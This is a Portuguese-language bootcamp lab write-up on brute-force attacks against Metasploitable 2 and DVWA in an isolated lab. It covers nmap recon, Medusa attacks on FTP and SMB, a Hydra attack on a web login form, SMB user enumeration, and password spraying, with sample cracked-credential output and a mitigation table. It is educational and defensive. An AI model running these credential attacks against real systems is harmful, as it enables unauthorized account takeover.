# Simulação de Ataque de Força Bruta com Medusa e Kali Linux

Documentação do projeto prático do Bootcamp Santander — Cibersegurança do Zero à Prática (DIO).

O objetivo foi reproduzir, em ambiente de laboratório isolado, ataques de força bruta contra três serviços comuns (FTP, formulário web e SMB) utilizando o Medusa no Kali Linux, registrar os comandos e resultados, e levantar as medidas de defesa correspondentes a cada cenário.

## Aviso legal

Todas as técnicas descritas foram executadas em um laboratório fechado, com rede isolada (host-only) e máquinas propositalmente vulneráveis, criadas para fins de estudo (Metasploitable 2 e DVWA). A aplicação dessas técnicas contra sistemas, redes ou contas de terceiros sem autorização formal e por escrito constitui crime no Brasil, previsto na Lei nº 12.737/2012 e na Lei nº 14.155/2021. O material tem finalidade exclusivamente educacional.

## Sumário

- [Conceitos](#conceitos)
- [Ferramentas utilizadas](#ferramentas-utilizadas)
- [Ambiente de laboratório](#ambiente-de-laboratório)
- [Reconhecimento](#reconhecimento)
- [Wordlists](#wordlists)
- [Cenário 1 — FTP](#cenário-1--ftp)
- [Cenário 2 — Formulário web (DVWA)](#cenário-2--formulário-web-dvwa)
- [Cenário 3 — SMB e password spraying](#cenário-3--smb-e-password-spraying)
- [Limitações do Medusa](#limitações-do-medusa)
- [Medidas de mitigação](#medidas-de-mitigação)
- [Conclusão](#conclusão)
- [Referências](#referências)

## Conceitos

Um ataque de força bruta tenta descobrir uma credencial testando automaticamente várias combinações de usuário e senha. As variações relevantes para este projeto são:

- **Ataque de dicionário**: testa senhas a partir de uma lista pré-definida (wordlist), em vez de todas as combinações possíveis. É a abordagem usada aqui, por ser viável em tempo razoável.
- **Password spraying**: testa uma única senha comum contra muitos usuários. Por fazer poucas tentativas por conta, costuma não acionar políticas de bloqueio por tentativas repetidas, o que o torna especialmente eficaz em ambientes corporativos.
- **Credential stuffing**: reutiliza pares de usuário e senha obtidos em vazamentos, explorando o reuso de credenciais entre serviços.

## Ferramentas utilizadas

O Kali Linux reúne diversas ferramentas para esse tipo de teste. Durante o bootcamp foram apresentadas Hydra, Ncrack, John the Ripper, WPScan e Patator, além do Medusa, que é o foco deste projeto.

O Medusa foi escolhido por ser modular, rápido (executa tentativas em paralelo) e suportar diretamente os serviços de rede testados aqui (FTP e SMB). No cenário web, o Hydra foi utilizado por lidar melhor com formulários HTTP.

| Serviço testado | Ferramenta | Módulo/Método |
|---|---|---|
| FTP | Medusa | `ftp` |
| Formulário web (DVWA) | Hydra | `http-post-form` |
| SMB | Medusa | `smbnt` |

## Ambiente de laboratório

O laboratório é composto por duas máquinas virtuais no VirtualBox, conectadas por uma rede host-only, sem rota para a internet:

- **Kali Linux** — máquina atacante, com as ferramentas já instaladas.
- **Metasploitable 2** — alvo vulnerável, que expõe FTP, SMB e HTTP com configurações inseguras. O DVWA acompanha a imagem.

A opção pela rede host-only é o que mantém o teste dentro de limites éticos: as duas VMs enxergam uma à outra, mas nenhum tráfego sai do host.

Endereçamento usado nesta documentação (ajuste conforme o seu ambiente):

```
Kali Linux (atacante)        192.168.56.10
Metasploitable 2 (alvo)      192.168.56.101
Rede host-only               192.168.56.0/24
```

As credenciais padrão do Metasploitable 2 (`msfadmin/msfadmin`, entre outras) são de conhecimento público por se tratar de uma imagem de treino, e foram usadas apenas para confirmar que os acessos obtidos pelos ataques eram válidos.

## Reconhecimento

Antes do ataque, é necessário identificar os serviços expostos no alvo. A varredura foi feita com o Nmap:

```bash
nmap -sV -p- 192.168.56.101 -oN recon_alvo.txt
```

Resultado resumido no Metasploitable 2:

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1
80/tcp   open  http        Apache httpd 2.2.8
139/tcp  open  netbios-ssn Samba smbd 3.X
445/tcp  open  netbios-ssn Samba smbd 3.X
```

A varredura confirma os três serviços trabalhados no projeto: FTP (21), HTTP/DVWA (80) e SMB (139/445).

## Wordlists

Para demonstrar o conceito em laboratório, foram usadas listas reduzidas de usuários e senhas, disponíveis na pasta [`wordlists`](./wordlists). Em um teste real, o mais comum é partir de listas consolidadas, como a `rockyou.txt` (já incluída no Kali em `/usr/share/wordlists/`), ou gerar listas específicas com ferramentas como `crunch` e `cewl`.

Exemplo de geração de uma lista numérica com o crunch:

```bash
crunch 4 6 0123456789 -o numericas.txt
```

## Cenário 1 — FTP

O serviço FTP do Metasploitable 2 (vsftpd) autentica por usuário e senha e não aplica bloqueio por tentativas, o que o torna adequado para a demonstração.

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4 -f
```

Principais parâmetros:

| Parâmetro | Função |
|---|---|
| `-h` | Host alvo (`-H` para um arquivo com vários hosts) |
| `-U` / `-u` | Lista de usuários / usuário único |
| `-P` / `-p` | Lista de senhas / senha única |
| `-M` | Módulo do serviço |
| `-t` | Threads em paralelo |
| `-f` | Encerra ao encontrar a primeira credencial válida |

Saída (exemplo):

```
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: msfadmin Password: 123456 (1 of 8)  [FAILED]
ACCOUNT CHECK: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin (4 of 8) [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin
```

Validação do acesso obtido:

```bash
ftp 192.168.56.101
# usuário: msfadmin / senha: msfadmin
```

## Cenário 2 — Formulário web (DVWA)

A autenticação em formulários web ocorre via requisição HTTP POST e, em geral, inclui um token anti-CSRF. Nesse cenário o Hydra foi preferido ao Medusa, por tratar formulários HTTP de forma mais direta.

Com o DVWA no nível de segurança "low":

```bash
hydra 192.168.56.101 http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=login.php" \
  -l admin -P wordlists/senhas.txt -V
```

O marcador `F=login.php` indica a condição de falha: se a resposta redireciona de volta para a página de login, a tentativa não teve sucesso. Os marcadores `^USER^` e `^PASS^` são substituídos pelos valores testados.

Observação sobre o token CSRF: o DVWA usa um campo `user_token` que muda a cada requisição. Em testes mais fiéis, é preciso capturar esse token dinamicamente antes de cada tentativa, normalmente com um script próprio (por exemplo em Python, usando `requests` e `BeautifulSoup`). No nível "low", com o token desabilitado, o comando acima é suficiente para a demonstração.

Resultado esperado:

```
[80][http-post-form] host: 192.168.56.101   login: admin   password: password
```

## Cenário 3 — SMB e password spraying

Este cenário simula uma configuração corporativa frágil: vários usuários e reuso de uma senha fraca.

Enumeração dos usuários do alvo:

```bash
enum4linux -a 192.168.56.101 | tee enum_smb.txt
nmap --script smb-enum-users -p 445 192.168.56.101
```

A partir da lista de usuários obtida, o password spraying fixa uma senha e varia os usuários, justamente para reduzir o número de tentativas por conta:

```bash
medusa -h 192.168.56.101 -U wordlists/usuarios.txt -p "senha123" -M smbnt -t 2
```

Confirmada uma credencial válida, o acesso aos compartilhamentos foi validado com o smbclient:

```bash
smbclient -L //192.168.56.101 -U msfadmin
smbclient //192.168.56.101/tmp -U msfadmin
```

## Limitações do Medusa

Pontos observados durante o uso da ferramenta:

- O suporte a formulários web mais complexos (com token CSRF, JavaScript ou múltiplas etapas) é limitado; nesses casos o Hydra ou um script dedicado são mais adequados.
- O volume de conexões gerado é alto e facilmente detectável por soluções de IDS/IPS e pela análise de logs.
- Não contorna mecanismos como CAPTCHA, autenticação multifator ou bloqueio por tentativas, o que é o comportamento esperado de uma defesa bem configurada.
- A eficácia depende diretamente da qualidade da wordlist: uma senha forte fora da lista inviabiliza o ataque.

## Medidas de mitigação

O propósito do teste é orientar a defesa. Para cada vetor explorado, as contramedidas recomendadas são:

| Vetor | Mitigação |
|---|---|
| Senhas fracas | Política de senhas fortes e bloqueio de senhas comuns ou já vazadas |
| Acesso com senha correta | Autenticação multifator (MFA) |
| Tentativas repetidas | Bloqueio de conta, limitação de taxa e atraso progressivo após falhas |
| Detecção | Fail2ban, correlação de eventos em SIEM e alertas de login anômalo |
| Exposição de serviços | Restrição de FTP/SMB a VPN ou IPs confiáveis e desativação de protocolos legados |
| Formulários web | Token anti-CSRF, CAPTCHA, WAF e bloqueio por IP |
| Configuração | Remoção de credenciais padrão e aplicação do princípio do menor privilégio |

## Conclusão

O projeto cobriu o ciclo completo de um teste de força bruta em ambiente controlado: reconhecimento, preparação das wordlists, execução contra FTP, formulário web e SMB, validação dos acessos e definição das mitigações.

Os ataques de força bruta são simples de executar, mas igualmente simples de prevenir quando as boas práticas estão em vigor. A escolha da ferramenta depende do alvo — Medusa para serviços de rede, Hydra para formulários web e John the Ripper para quebra de hashes offline. O password spraying merece atenção particular por contornar bloqueios baseados em tentativas por conta, o que reforça a importância da autenticação multifator. Mais do que executar o ataque, o valor do exercício está em converter cada falha identificada em uma correção concreta.

## Referências

- [Kali Linux](https://www.kali.org/)
- [Medusa](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap](https://nmap.org/book/man.html)
- [Metasploitable 2 (Rapid7)](https://docs.rapid7.com/metasploit/metasploitable-2/)
